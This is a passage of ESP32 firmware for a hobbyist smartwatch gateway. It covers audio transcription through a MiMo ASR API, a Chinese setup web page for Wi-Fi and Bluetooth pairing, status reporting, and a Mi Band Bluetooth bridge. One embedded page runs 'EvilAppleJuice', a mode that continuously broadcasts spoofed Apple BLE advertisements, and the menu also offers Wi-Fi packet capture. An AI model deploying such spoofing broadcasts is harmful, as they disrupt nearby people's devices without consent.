  if (ok && pcmBytes > 0) ok = writePcmWavHeader(wav, pcmBytes);
  if (!ok && error.isEmpty()) error = "wav_header_finalize_failed";
  wav.close();
  if (!ok || pcmBytes == 0) {
    SPIFFS.remove(wavPath);
    if (error.isEmpty()) error = "no_audio_decoded";
    return false;
  }
  Serial.printf("WATCH_ASR_WAV_READY aggregates=%lu opus_frames=%lu pcm_bytes=%lu sample_rate=%u\n",
                static_cast<unsigned long>(aggregates), static_cast<unsigned long>(decodedFrames),
                static_cast<unsigned long>(pcmBytes), static_cast<unsigned>(kWatchAsrSampleRate));
  return true;
}

class MiMoAsrBodyStream : public Stream {
 public:
  MiMoAsrBodyStream(File file, const String& modelName, const String& language)
      : file_(file),
        prefix_(String("{\"model\":\"") + jsonEscape(modelName) +
                "\",\"messages\":[{\"role\":\"user\",\"content\":[{\"type\":\"input_audio\",\"input_audio\":{\"data\":\"data:audio/wav;base64,"),
        suffix_(String("\"}}]}],\"asr_options\":{\"language\":\"") + jsonEscape(language) + "\"}}") {
    const size_t fileSize = file_ ? file_.size() : 0;
    base64Length_ = 4 * ((fileSize + 2) / 3);
    totalLength_ = prefix_.length() + base64Length_ + suffix_.length();
  }

  size_t contentLength() const { return totalLength_; }
  int available() override {
    const size_t remaining = totalLength_ > emitted_ ? totalLength_ - emitted_ : 0;
    return remaining > static_cast<size_t>(INT_MAX) ? INT_MAX : static_cast<int>(remaining);
  }
  int read() override {
    if (peeked_ >= 0) { const int value = peeked_; peeked_ = -1; ++emitted_; return value; }
    const int value = readInternal();
    if (value >= 0) ++emitted_;
    return value;
  }
  int peek() override {
    if (peeked_ < 0) peeked_ = readInternal();
    return peeked_;
  }
  void flush() override {}
  size_t write(uint8_t) override { return 0; }

 private:
  static String jsonEscape(const String& value) {
    String out; out.reserve(value.length() + 8);
    for (size_t i = 0; i < value.length(); ++i) {
      const char c = value[i];
      if (c == '\\' || c == '"') { out += '\\'; out += c; }
      else if (c == '\n') out += "\\n";
      else if (c == '\r') out += "\\r";
      else if (static_cast<uint8_t>(c) >= 0x20) out += c;
    }
    return out;
  }

  bool fillBase64() {
    if (!file_ || !file_.available()) return false;
    uint8_t raw[768]{}; // divisible by 3 -> 1024 Base64 bytes for full chunks.
    const size_t got = file_.read(raw, sizeof(raw));
    if (!got) return false;
    size_t encoded = 0;
    if (mbedtls_base64_encode(base64_, sizeof(base64_), &encoded, raw, got) != 0) return false;
    base64Pos_ = 0;
    base64Size_ = encoded;
    return true;
  }

  int readInternal() {
    if (prefixPos_ < prefix_.length()) return static_cast<uint8_t>(prefix_[prefixPos_++]);
    if (base64Pos_ < base64Size_) return base64_[base64Pos_++];
    if (file_ && file_.available()) {
      if (!fillBase64()) return -1;
      return base64_[base64Pos_++];
    }
    if (suffixPos_ < suffix_.length()) return static_cast<uint8_t>(suffix_[suffixPos_++]);
    return -1;
  }

  File file_;
  String prefix_, suffix_;
  size_t prefixPos_ = 0, suffixPos_ = 0;
  size_t base64Length_ = 0, totalLength_ = 0, emitted_ = 0;
  uint8_t base64_[1025]{};
  size_t base64Pos_ = 0, base64Size_ = 0;
  int peeked_ = -1;
};

bool mimoAsrRequest(const char* wavPath, String& transcript, String& error) {
  if (WiFi.status() != WL_CONNECTED) { error = "wifi_not_connected"; return false; }
  if (apiKey.isEmpty()) { error = "mimo_api_key_missing"; return false; }
  File wav = SPIFFS.open(wavPath, FILE_READ);
  if (!wav) { error = "asr_wav_missing"; return false; }
  if (wav.size() > 7 * 1024 * 1024) { wav.close(); error = "asr_audio_too_large"; return false; }

  const String language = (asrLanguage == "zh" || asrLanguage == "en") ? asrLanguage : "auto";
  const String activeAsrModel = asrModel.isEmpty() ? "mimo-v2.5-asr" : asrModel;
  MiMoAsrBodyStream requestStream(wav, activeAsrModel, language);
  const String url = cleanBase(baseUrl) + "/chat/completions";
  WiFiClient plain;
  WiFiClientSecure secure;
  HTTPClient http;
  if (!beginHttp(url, http, plain, secure, error)) { wav.close(); return false; }
  http.setTimeout(45000);
  http.addHeader("Content-Type", "application/json");
  http.addHeader("Authorization", "Bearer " + apiKey);
  const int code = http.sendRequest("POST", &requestStream, requestStream.contentLength());
  const String response = http.getString();
  http.end();
  wav.close();
  if (code < 200 || code >= 300) {
    error = "asr_http_" + String(code) + ":" + response.substring(0, 384);
    return false;
  }
  JsonDocument res;
  if (deserializeJson(res, response)) { error = "asr_json_invalid"; return false; }
  const char* text = res["choices"][0]["message"]["content"] | nullptr;
  if (!text || !*text) { error = "asr_text_missing"; return false; }
  transcript = text;
  transcript.trim();
  if (transcript.length() > 740) transcript = transcript.substring(0, 740);
  return !transcript.isEmpty();
}

void updateAsrStatus(const String& transcript, const String& error, const String& answer) {
  if (gBridgeStateMutex && xSemaphoreTake(gBridgeStateMutex, pdMS_TO_TICKS(250)) == pdTRUE) {
    snprintf(gLastAsrTranscript, sizeof(gLastAsrTranscript), "%s", transcript.c_str());
    snprintf(gLastAsrError, sizeof(gLastAsrError), "%s", error.c_str());
    snprintf(gLastAiAnswer, sizeof(gLastAiAnswer), "%s", answer.c_str());
    xSemaphoreGive(gBridgeStateMutex);
  } else {
    snprintf(gLastAsrTranscript, sizeof(gLastAsrTranscript), "%s", transcript.c_str());
    snprintf(gLastAsrError, sizeof(gLastAsrError), "%s", error.c_str());
    snprintf(gLastAiAnswer, sizeof(gLastAiAnswer), "%s", answer.c_str());
  }
}

void watchAsrTaskMain(void* opaque) {
  AsrJobContext* job = static_cast<AsrJobContext*>(opaque);
  if (!job) {
    gWatchAsrTask = nullptr;
    vTaskDelete(nullptr);
    return;
  }
  const bool finalResult = job->finalResult;
  const uint32_t sessionId = job->sessionId;
  const String packetPath = job->packetPath;
  const String wavPath = job->wavPath;
  delete job;

  String error, transcript, answer;
  bool ok = decodeWatchOpusPacketsToWav(packetPath.c_str(), wavPath.c_str(), error);
  if (ok) ok = mimoAsrRequest(wavPath.c_str(), transcript, error);

  AsrResultMessage result;
  result.ok = ok;
  result.finalResult = finalResult;
  result.sessionId = sessionId;
  if (ok) snprintf(result.text, sizeof(result.text), "%s", transcript.c_str());
  else snprintf(result.error, sizeof(result.error), "%s", error.c_str());
  updateAsrStatus(transcript, error, "");
  if (gAsrResultQueue) xQueueSend(gAsrResultQueue, &result, pdMS_TO_TICKS(100));

  if (ok) {
    Serial.printf("WATCH_ASR_RESULT session=%lu final=%s text_bytes=%u\n",
                  static_cast<unsigned long>(sessionId), finalResult ? "true" : "false",
                  static_cast<unsigned>(transcript.length()));
    if (finalResult && chatAfterAsr) {
      String chatError;
      if (mimoWatchRequest(transcript, answer, chatError)) {
        updateAsrStatus(transcript, "", answer);
        Serial.printf("WATCH_MIMO_CHAT_RESULT session=%lu answer_bytes=%u context_turns=%u native_answer_return=false\n",
                      static_cast<unsigned long>(sessionId), static_cast<unsigned>(answer.length()),
                      static_cast<unsigned>(gWatchContextCount));
      } else {
        updateAsrStatus(transcript, "chat:" + chatError, "");
        Serial.printf("WATCH_MIMO_CHAT_FAILED session=%lu reason=%s\n",
                      static_cast<unsigned long>(sessionId), chatError.c_str());
      }
      gXiaoAiAssistantDoneSessionId = sessionId;
    }
  } else {
    Serial.printf("WATCH_ASR_FAILED session=%lu final=%s reason=%s\n",
                  static_cast<unsigned long>(sessionId), finalResult ? "true" : "false", error.c_str());
    if (finalResult && chatAfterAsr) gXiaoAiAssistantDoneSessionId = sessionId;
  }

  SPIFFS.remove(packetPath.c_str());
  SPIFFS.remove(wavPath.c_str());
  gWatchAsrTask = nullptr;
  vTaskDelete(nullptr);
}

bool scheduleWatchAsrJob(const char* packetPath, const char* wavPath, bool finalResult, uint32_t sessionId) {
  if (gWatchAsrTask || !packetPath || !wavPath || sessionId == 0) return false;
  if (!gAsrResultQueue) gAsrResultQueue = xQueueCreate(2, sizeof(AsrResultMessage));
  if (!gAsrResultQueue) return false;

  AsrJobContext* job = new AsrJobContext();
  if (!job) {
    Serial.println("WATCH_ASR_JOB_ALLOC_FAILED");
    return false;
  }
  job->finalResult = finalResult;
  job->sessionId = sessionId;
  snprintf(job->packetPath, sizeof(job->packetPath), "%s", packetPath);
  snprintf(job->wavPath, sizeof(job->wavPath), "%s", wavPath);
  BaseType_t created = xTaskCreatePinnedToCore(watchAsrTaskMain, finalResult ? "hoshino_asr_final" : "hoshino_asr_partial",
                                               kWatchAsrTaskStackBytes, job, 1, &gWatchAsrTask, 1);
  if (created != pdPASS) {
    delete job;
    gWatchAsrTask = nullptr;
    Serial.println("WATCH_ASR_TASK_CREATE_FAILED");
    return false;
  }
  Serial.printf("WATCH_ASR_TASK_STARTED session=%lu final=%s model=mimo-v2.5-asr decode=opus_5x80_to_wav16k\n",
                static_cast<unsigned long>(sessionId), finalResult ? "true" : "false");
  return true;
}

const char kWebUi[] PROGMEM = R"HTML(
<!doctype html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>xiazixua ESP32 Watch Gateway</title>
<style>body{font-family:system-ui;background:#0c1118;color:#eef4ff;max-width:720px;margin:auto;padding:20px}input,button{box-sizing:border-box;width:100%;padding:11px;margin:5px 0;border-radius:9px;border:1px solid #334;background:#151d29;color:#fff}button{background:#2c6bed;cursor:pointer}.row{display:grid;grid-template-columns:1fr 1fr;gap:10px}.card{background:#111923;padding:15px;border-radius:12px;margin:12px 0}label{display:block;margin-top:8px}.choice{display:flex;justify-content:space-between;gap:12px;text-align:left}.choice small{opacity:.7;white-space:nowrap}.muted{opacity:.72;font-size:.9em}pre{white-space:pre-wrap;word-break:break-word;background:#080d13;padding:12px;border-radius:8px}.switch-btn{background:#e23b3b}@media(max-width:650px){.row{grid-template-columns:1fr}}</style></head><body>
<h2>xiazixua ESP32 Watch Gateway</h2><p class="muted">选择家庭 Wi-Fi 与手表，填入手表 AuthKey 后保存即可。</p>

<div class="card" style="border:1px solid #2c6bed">
<b>说明</b>
<ul style="margin:8px 0;padding-left:20px">
<li><b>LED 状态指示</b>：WiFi+手表都连上时根据网络流量动态闪烁（无流量=灭 | 流量越大闪越快灭越快，1-10b/s亮3秒灭2秒 → 10mb+亮0.1秒灭0.1秒） | 亮3秒灭1秒=只有WiFi | 亮5秒灭2秒=只有手表 | 亮1秒灭1秒=都没连上</li>
<li><b>自动重连</b>：未连接时按 <b>3s → 5s → 10s → 30s → 60s</b> 阶梯退避并保持 60s 重试；「10分钟无连接自动恢复出厂」可在下方开启（默认关闭）。</li>
<li><b>重新配网</b>：长按开发板 BOOT 键 <b>10秒</b>，设备重启回到此热点。</li>
<li><b>热点密码</b>：默认 12345678</li>
</ul>
</div>

<div class=card><h3>家庭 Wi-Fi</h3><button onclick=scanWifi()>扫描附近网络</button><p class=muted id=wifiStatus>点击扫描，然后选择你的家庭网络。</p><div id=networks></div><label>已选网络<input id=ssid autocomplete=off placeholder="扫描后点击网络；隐藏网络可手动填写"></label><label>Wi-Fi 密码<input id=wp type=text autocomplete=off placeholder="输入该网络的密码"></label></div>

<div class=card><h3>手表蓝牙</h3><button onclick=scanBluetooth()>扫描附近蓝牙设备</button><button onclick=testBluetooth() style=margin-top:8px;background:#1a7a4c>测试蓝牙连接</button><p class=muted id=bluetoothStatus>选择你的手表，设备地址会自动填入。</p><div id=bluetoothDevices></div><label>已选手表 MAC<input id=mac placeholder="扫描后点击手表；也可手动填写"></label><label>Watch AuthKey（32位）<input id=wauth type=text autocomplete=off placeholder="粘贴手表对应的 AuthKey"></label></div>

<div class=card><h3>热点密码（可选）</h3><label>Vela-Bridge 密码<input id=ap type=text value="12345678" minlength=8></label></div>

<div class=card><h3>恢复出厂设置（可选）</h3><label style="display:flex;align-items:center;gap:10px;cursor:pointer"><input id=autoReset type=checkbox style="width:auto;margin:0;transform:scale(1.2)"><span>10 分钟无连接自动恢复出厂（默认关闭）</span></label><p class=muted>开启后，若连续 10 分钟未连接成功，将清除 Wi-Fi 与手表配网并重启进入配网热点。</p></div>

<button onclick=save()>保存并连接</button>
<pre id=o>Ready</pre>

<div class=card style="border:1px solid #e23b3b;margin-top:20px">
<h3 style="color:#e23b3b">其他工具</h3>
<p class=muted>切换到其他项目。切换后设备将重启。WiFi热点保持开启，可通过热点页面切回。</p>
<button class=switch-btn onclick=switchProj(2)>切换到项目2（BLE广播）</button>
<button class=switch-btn onclick=switchProj(3) style=margin-top:8px>切换到项目3（WiFi抓包）</button>
<button class=switch-btn onclick=switchProj(4) style=margin-top:8px>切换到项目4（手环上网·废弃）</button>
<button class=switch-btn onclick=switchProj(5) style=margin-top:8px>切换到项目5（网络测速）</button>
<button class=switch-btn onclick=switchProj(6) style=margin-top:8px>切换到空中升级</button>
</div>

<script>
const o=document.getElementById('o');
async function setupApi(path,opt={}){try{let r=await fetch(path,opt);let t=await r.text();try{return JSON.parse(t)}catch(e){o.textContent=t;return{ok:false,error:'invalid_response'}}}catch(e){return{ok:false,error:String(e)}}}
function chooseWifi(name){ssid.value=name;wp.focus();wifiStatus.textContent='已选择：'+name+'。请输入密码后保存。'}
function renderNetworks(items){const box=document.getElementById('networks');box.replaceChildren();for(const item of items){const b=document.createElement('button');b.className='choice';const name=document.createElement('span');name.textContent=item.ssid;const meta=document.createElement('small');meta.textContent=item.rssi+' dBm'+(item.secure?' · 加密':' · 开放');b.append(name,meta);b.onclick=()=>chooseWifi(item.ssid);box.append(b)}}
function chooseBluetooth(address,name){mac.value=address;wauth.focus();bluetoothStatus.textContent='已选择：'+name+'（'+address+'）。请输入 AuthKey 后保存。'}
function renderBluetooth(items){const box=document.getElementById('bluetoothDevices');box.replaceChildren();for(const item of items){const b=document.createElement('button');b.className='choice';const name=document.createElement('span');name.textContent=item.name||'未命名设备';const meta=document.createElement('small');meta.textContent=item.address+' · '+item.rssi+' dBm';b.append(name,meta);b.onclick=()=>chooseBluetooth(item.address,item.name||'未命名设备');box.append(b)}}
async function pollWifi(){let d=await setupApi('/setup/wifi/scan');if(!d.ok){wifiStatus.textContent='扫描失败：'+(d.error||'未知错误');return}if(d.scanning){setTimeout(pollWifi,700);return}if(!d.ready){wifiStatus.textContent='扫描尚未开始。';return}renderNetworks(d.networks||[]);wifiStatus.textContent=(d.networks||[]).length?'请选择一个网络。':'没有发现网络；可手动填写 SSID。'}
async function scanWifi(){wifiStatus.textContent='正在扫描…';document.getElementById('networks').replaceChildren();let d=await setupApi('/setup/wifi/scan?start=1');if(!d.ok){wifiStatus.textContent='扫描启动失败：'+(d.error||'未知错误');return}setTimeout(pollWifi,700)}
async function pollBluetooth(){let d=await setupApi('/setup/bluetooth/scan');if(!d.ok){bluetoothStatus.textContent='扫描失败：'+(d.error||'未知错误');return}if(d.scanning){setTimeout(pollBluetooth,700);return}if(!d.ready){bluetoothStatus.textContent='扫描尚未开始。';return}renderBluetooth(d.devices||[]);bluetoothStatus.textContent=(d.devices||[]).length?'请选择你的手表。':'没有发现设备；可手动填写 MAC。'}
async function scanBluetooth(){bluetoothStatus.textContent='正在扫描经典蓝牙（约8秒）…';document.getElementById('bluetoothDevices').replaceChildren();let d=await setupApi('/setup/bluetooth/scan?start=1');if(!d.ok){bluetoothStatus.textContent='扫描启动失败：'+(d.error||'未知错误');return}setTimeout(pollBluetooth,700)}
async function testBluetooth(){let m=mac.value.trim();if(!m||m.length!=17){o.textContent='请先填写或选择手表MAC地址';return}o.textContent='正在测试蓝牙连接（约5-10秒）…';let d=await setupApi('/setup/bluetooth/test?mac='+encodeURIComponent(m));if(d.ok){o.textContent='✅ 蓝牙连接测试成功！\n手表MAC: '+m+'\n通道: '+(d.channel||'自动')+'\n可保存配置。'}else{o.textContent='❌ 蓝牙连接测试失败：'+(d.error||'未知错误')+'\n'+(d.message||'')}}
async function save(){let body={ssid:ssid.value,wifiPassword:wp.value,watchMac:mac.value,watchAuthKey:wauth.value,apPassword:ap.value,autoFactoryReset:document.getElementById('autoReset').checked};let d=await setupApi('/setup',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(body)});if(d.ok){o.textContent='✅ 配置已保存，设备正在重启并连接家庭 Wi-Fi…'}else{o.textContent='❌ 保存失败：'+(d.error||JSON.stringify(d))}}
setupApi('/setup/status').then(d=>{if(d&&d.ok){document.getElementById('autoReset').checked=!!d.autoFactoryReset}});
async function switchProj(t){var names={1:'项目1（手表网关）',2:'项目2（BLE广播）',3:'项目3（WiFi抓包）',4:'项目4（手环上网·废弃）',5:'项目5（网络测速）',6:'空中升级'};if(!confirm('确定要切换到'+names[t]+'吗？\n设备将重启。'))return;o.textContent='正在切换…';let d=await setupApi('/setup/project/switch?target='+t,{method:'POST'});if(d.ok){o.textContent='✅ 正在切换到'+names[t]+'，设备重启中…'}else{o.textContent='❌ 切换失败：'+(d.error||JSON.stringify(d))}}
</script>
<div class=card style="text-align:center;margin-top:20px">
<h3>关于作者</h3>
<p>作者：xiazixua</p>
<p><a href="https://m.bilibili.com/space/2132666053" target="_blank" style="color:#2c6bed;text-decoration:underline">前往作者B站主页</a></p>
<p><a href="https://www.coolapk.com/u/21850863?from=qr" target="_blank" style="color:#2c6bed;text-decoration:underline">前往作者酷安主页</a></p>
</div>
</body></html>
)HTML";


const char kProject2WebUi[] PROGMEM = R"HTML2(
<!doctype html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>EvilAppleJuice BLE</title>
<style>body{font-family:system-ui;background:#0c1118;color:#eef4ff;max-width:720px;margin:auto;padding:20px}button{box-sizing:border-box;width:100%;padding:14px;margin:5px 0;border-radius:9px;border:1px solid #334;background:#2c6bed;color:#fff;cursor:pointer;font-size:16px}.card{background:#111923;padding:15px;border-radius:12px;margin:12px 0}.muted{opacity:.72;font-size:.9em}.switch-btn{background:#e23b3b}</style></head><body>
<h2>EvilAppleJuice · BLE 广播工具</h2>
<div class=card>
<p>BLE 广播正在运行中。设备会持续模拟 Apple 设备的蓝牙广播信号。</p>
<p class=muted>LED 指示灯：亮2秒灭1秒循环（项目2模式）。</p>
<p class=muted>WiFi 热点已开启，可保持连接。切换回项目1后设备将重启进入手表网关模式。</p>
</div>
<div class=card style="border:1px solid #e23b3b">
<h3 style="color:#e23b3b">切换项目</h3>
<p class=muted>切换到其他项目。设备将重启。WiFi热点保持开启。</p>
<button class=switch-btn onclick=switchProj(1)>切换到项目1（手表网关）</button>
<button class=switch-btn onclick=switchProj(3) style=margin-top:8px>切换到项目3（WiFi抓包）</button>
<button class=switch-btn onclick=switchProj(4) style=margin-top:8px>切换到项目4（手环上网·废弃）</button>
<button class=switch-btn onclick=switchProj(5) style=margin-top:8px>切换到项目5（网络测速）</button>
<button class=switch-btn onclick=switchProj(6) style=margin-top:8px>切换到空中升级</button>
</div>
<pre id=o style="margin-top:12px"></pre>
<script>
async function switchProj(t){var names={1:'项目1（手表网关）',2:'项目2（BLE广播）',3:'项目3（WiFi抓包）',4:'项目4（手环上网·废弃）',5:'项目5（网络测速）',6:'空中升级'};if(!confirm('确定要切换到'+names[t]+'吗？\n设备将重启。'))return;document.getElementById('o').textContent='正在切换…';try{let r=await fetch('/setup/project/switch?target='+t,{method:'POST'});let tt=await r.text();try{let d=JSON.parse(tt);document.getElementById('o').textContent=d.ok?'✅ 正在切换到'+names[t]+'，设备重启中…':'❌ '+d.error}catch(e){document.getElementById('o').textContent=tt}}catch(e){document.getElementById('o').textContent='错误：'+e}}
</script>
<div class=card style="text-align:center;margin-top:20px">
<h3>关于作者</h3>
<p>作者：xiazixua</p>
<p><a href="https://m.bilibili.com/space/2132666053" target="_blank" style="color:#58a5ff;text-decoration:underline">前往作者B站主页</a></p>
<p><a href="https://www.coolapk.com/u/21850863?from=qr" target="_blank" style="color:#58a5ff;text-decoration:underline">前往作者酷安主页</a></p>
</div>
</body></html>
)HTML2";
void setWatchBridgeState(const char* state) {
  if (!state) state = "unknown";
  if (gBridgeStateMutex && xSemaphoreTake(gBridgeStateMutex, pdMS_TO_TICKS(100)) == pdTRUE) {
    snprintf(gWatchBridgeState, sizeof(gWatchBridgeState), "%s", state);
    xSemaphoreGive(gBridgeStateMutex);
  } else {
    snprintf(gWatchBridgeState, sizeof(gWatchBridgeState), "%s", state);
  }
}

String getWatchBridgeState() {
  char state[sizeof(gWatchBridgeState)]{};
  if (gBridgeStateMutex && xSemaphoreTake(gBridgeStateMutex, pdMS_TO_TICKS(100)) == pdTRUE) {
    snprintf(state, sizeof(state), "%s", gWatchBridgeState);
    xSemaphoreGive(gBridgeStateMutex);
  } else {
    snprintf(state, sizeof(state), "%s", gWatchBridgeState);
  }
  return String(state);
}

void watchBridgeTaskMain(void*) {
  gWatchBridgeRunning = true;
  gWatchBridgeStopRequested = false;
  setWatchBridgeState("connecting");
  String mac = watchMac;
  String auth = watchAuthKey;
  authenticateWatchSpp(mac, auth);
  auth = "";
  // Bluetooth SPP is up; now bring up home Wi-Fi for the QuickApp network
  // bridge (NAPT). This keeps heap large/unfragmented during BT init.
  connectWifi();
  gWatchConnected = false;
  gWatchBridgeRunning = false;
  gWatchBridgeStopRequested = false;
  gLastWatchReconnectAttemptMs = millis();
  if (gWatchReconnectFailCount < kReconnectBackoffCount) {
    gWatchReconnectFailCount++;
  }
  setWatchBridgeState("idle");
  gWatchBridgeTask = nullptr;
  vTaskDelete(nullptr);
}

bool startWatchBridge(String& error) {
  gWatchAutoReconnectSuppressed = false;
  if (gWatchBridgeRunning || gWatchBridgeTask) { error = "already_running"; return false; }
  if (watchMac.length() != 17) { error = "watch_mac_missing"; return false; }
  if (watchAuthKey.length() != 32) { error = "watch_auth_key_missing"; return false; }
  // Home Wi-Fi is connected lazily AFTER Bluetooth auth succeeds, so the
  // Bluetooth controller can init while the heap is still large and unfragmented.
  gWatchBridgeStopRequested = false;
  setWatchBridgeState("starting");
  const BaseType_t created = xTaskCreatePinnedToCore(watchBridgeTaskMain, "hoshino_watch", 6144,
                                                     nullptr, 2, &gWatchBridgeTask, 1);
  if (created != pdPASS) {
    gWatchBridgeTask = nullptr;
    setWatchBridgeState("task_create_failed");
    error = "watch_task_create_failed";
    return false;
  }
  return true;
}

void stopWatchBridge() {
  gWatchAutoReconnectSuppressed = true;
  gWatchBridgeStopRequested = true;
  setWatchBridgeState("stopping");
}

void handleStatus(bool publicSetup) {
  const bool watchFetchProbe = server.arg("source") == "watch_quickapp";
  const bool setupApClient = isSetupApClient();
  // The watch itself may probe this endpoint through channel 7 before an admin
  // token exists in its HTTP client. Return only non-sensitive liveness data in
  // that case. Home-LAN management requires the configured local token.
  if (publicSetup && watchFetchProbe && !setupApClient && !authorized()) {
    JsonDocument d;
    d["ok"] = true;
    d["bridge"] = "hoshino-esp32";
    d["watchFetchProbe"] = true;
    d["networkProxyReady"] = gWatchNetworkReady;
    d["wifi"] = WiFi.status() == WL_CONNECTED;
    sendJson(200, d);
    return;
  }
  if (!setupApClient && !requireAuth()) return;
  JsonDocument d;
  d["ok"] = true;
  d["bridge"] = "hoshino-esp32";
  d["version"] = 3;
  d["wifi"] = WiFi.status() == WL_CONNECTED;
  d["staIp"] = WiFi.localIP().toString();
  d["setupApIp"] = WiFi.softAPIP().toString();
  d["model"] = model;
  d["baseUrl"] = baseUrl;
  d["apiKeyConfigured"] = !apiKey.isEmpty();
  d["watchConfigured"] = watchMac.length() == 17 && watchAuthKey.length() == 32;
  d["watchMac"] = watchMac; // MAC is not a secret; auth key is intentionally never returned.
  d["sdpResolvedChannel"] = gWatchResolvedSppChannel;
  d["sdpSource"] = gWatchSdpSource;
  d["sdpCacheAgeMs"] = gWatchSdpResolvedMs ? millis() - gWatchSdpResolvedMs : 0;
  d["watchBridgeRunning"] = gWatchBridgeRunning;
  d["watchBridgeState"] = getWatchBridgeState();
  d["networkProxyReady"] = gWatchNetworkReady;
  d["networkRxPackets"] = gWatchNetworkRxPackets;
  d["networkTxPackets"] = gWatchNetworkTxPackets;
  d["networkDroppedPackets"] = gWatchNetworkDroppedPackets;
  d["lastAiAnswer"] = gLastAiAnswer;
  d["watchConversationTurns"] = gWatchContextCount;
  d["watchConversationIdleResetMs"] = kXiaoAiContextIdleResetMs;
  d["autoConnectWatch"] = autoConnectWatch;
  d["autoFactoryReset"] = autoFactoryResetEnabled;
  d["caConfigured"] = !caPem.isEmpty();
  d["insecureTls"] = allowInsecureTls;
  d["watchFetchProbe"] = watchFetchProbe;
  d["localTokenHint"] = "enter the local token configured during setup";
  sendJson(200, d);
}

// ==================== 项目4：小米手环上网桥接 ====================
// 使用 Classic BT SPP（和项目一完全相同的连接方式）

// 项目4 SPP 数据回调 — 累积到缓冲区，按 JSON 行解析
// 和 AstroBox 插件一样：始终接收数据，不依赖 proxy 状态
// （握手在 proxy 启动之前就需要处理）
static void p4SppDataCallback(const uint8_t* data, size_t len) {
  for (size_t i = 0; i < len; ++i) {
    char c = (char)data[i];
    gP4SppRxBuffer += c;
    if (gP4SppRxBuffer.length() > 8192) {
      gP4SppRxBuffer = "";
      gP4FetchErrors++;
      return;
    }
  }
  gP4LastActivityMs = millis();
}

// 前向声明
static void p4StopProxy();

// 项目4 蓝牙扫描任务（Classic BT 发现，和项目一相同）
static void p4BluetoothScanTask(void*) {
  memset(gP4BtResults, 0, sizeof(gP4BtResults));
  gP4BtResultCount = 0;
  gP4BtScanFailed = false;

  // 先结束可能存在的 BT 连接（仅在已连接时才断开）
  if (gP4SppConnected) {
    watchBt.disconnect();
    delay(100);
    watchBt.end();
    gP4SppConnected = false;
    delay(500);  // 给 BT controller 足够时间释放资源
  }
  // 注意：BT未初始化时不调watchBt.end()，否则会损坏控制器状态

  // 和项目一完全相同的方式初始化 Classic BT 并扫描
  if (!beginWatchBluetooth("Vela-P4-Scan")) {
    gP4BtScanFailed = true;
  } else {
    BTScanResults* results = watchBt.discover(kSetupBluetoothScanMs);
    if (!results) {
      gP4BtScanFailed = true;
    } else {
      for (int i = 0; i < results->getCount() &&
                      gP4BtResultCount < kSetupBluetoothScanMaxResults; ++i) {
        BTAdvertisedDevice* device = results->getDevice(i);
        if (!device) continue;
        SetupBluetoothDevice& target = gP4BtResults[gP4BtResultCount];
        const String name = serialSafeName(device->getName());
        String address = String(device->getAddress().toString().c_str());
        address.toUpperCase();
        snprintf(target.name, sizeof(target.name), "%s", name.c_str());
        snprintf(target.address, sizeof(target.address), "%s", address.c_str());
        target.rssi = device->getRSSI();
        target.cod = static_cast<uint32_t>(device->getCOD());
        ++gP4BtResultCount;
      }
      watchBt.discoverClear();
    }
    watchBt.end();
  }

  gP4BtScanReady = true;
  gP4BtScanRunning = false;
  Serial.printf("P4_BT_SCAN_COMPLETE ok=%s devices=%u\n",
                gP4BtScanFailed ? "false" : "true",
                static_cast<unsigned>(gP4BtResultCount));
  vTaskDelete(nullptr);
}

static bool p4StartBluetoothScan() {
  if (gP4BtScanRunning) return false;
  // 停止任何进行中的 BT 自动连接尝试，避免和扫描竞态
  gP4BtConnecting = false;
  gP4BtReconnectAttempts = 0;
  // 如果 SPP 已连接，先断开
  if (gP4SppConnected) {
    p4StopProxy();
    watchBt.disconnect();
    delay(100);
    watchBt.end();
    gP4SppConnected = false;
    gP4BtConnected = false;
    delay(300);
  }
  // 注意：BT未初始化时不调watchBt.end()，否则会损坏控制器状态
  gP4BtScanReady = false;
  gP4BtScanFailed = false;
  gP4BtScanRunning = true;
  const BaseType_t created = xTaskCreatePinnedToCore(
      p4BluetoothScanTask, "p4_bt_scan", 6144, nullptr, 1, nullptr, 1);
  if (created == pdPASS) return true;
  gP4BtScanRunning = false;
  gP4BtScanFailed = true;
  gP4BtScanReady = true;
  return false;
}

// 项目4 通过 SPP 发送 JSON 消息到手环
static void p4SendJson(const String& json) {
  if (!gP4SppConnected) return;
  String out = json + "\n";
  watchBt.write((const uint8_t*)out.c_str(), out.length());
  Serial.printf("P4_SPP_WRITE len=%d\n", (int)out.length());
}

// 项目4 初始化蓝牙 SPP 并连接手环（和项目一完全相同的方式）
static bool p4ConnectSpp(const String& addr) {
  uint8_t address[6];
  if (!parseWatchAddress(addr, address)) {
    Serial.println("P4_INVALID_ADDRESS");
    return false;
  }

  // 先结束旧连接（仅在已连接时才断开）
  if (gP4SppConnected) {
    watchBt.disconnect();
    delay(100);
    watchBt.end();
    gP4SppConnected = false;
    delay(500);
  }
  // 注意：BT未初始化时不调watchBt.end()，否则会损坏控制器状态

  // 初始化 Classic BT SPP（和项目一完全相同的 beginWatchBluetooth）
  if (!beginWatchBluetooth("Vela-MiBand")) {
    Serial.println("P4_BT_INIT_FAILED");
    return false;
  }
  // 覆盖数据回调：项目4 把数据放到 gP4SppRxBuffer 而不是 watchRxQueue
  watchBt.onData(p4SppDataCallback);

  // 通过 SDP 发现 SPP 通道并连接（和项目一相同）
  Serial.printf("P4_SPP_CONNECT addr=%s\n", addr.c_str());
  bool connected = connectWatchWithSdp(address, "p4_miband_fetch");
  if (connected) {
    gP4SppConnected = true;
    Serial.printf("P4_SPP_CONNECTED addr=%s channel=%d\n", addr.c_str(), gWatchResolvedSppChannel);
    return true;
  } else {
    Serial.println("P4_SPP_CONNECT_FAILED");
    watchBt.end();
    return false;
  }
}

// 从 SPP 缓冲区提取一条完整 JSON 消息（以换行或 } 匹配为界）
static String p4ExtractJsonMessage() {
  if (gP4SppRxBuffer.length() == 0) return "";
  // 优先按换行符分割
  int nl = gP4SppRxBuffer.indexOf('\n');
  if (nl >= 0) {
    String msg = gP4SppRxBuffer.substring(0, nl);
    gP4SppRxBuffer = gP4SppRxBuffer.substring(nl + 1);
    msg.trim();
    return msg;
  }
  // 尝试按大括号匹配
  int braceStart = gP4SppRxBuffer.indexOf('{');
  if (braceStart < 0) {
    gP4SppRxBuffer = "";
    return "";
  }
  int depth = 0;
  bool inStr = false;
  for (int i = braceStart; i < (int)gP4SppRxBuffer.length(); ++i) {
    char c = gP4SppRxBuffer[i];
    if (inStr) {
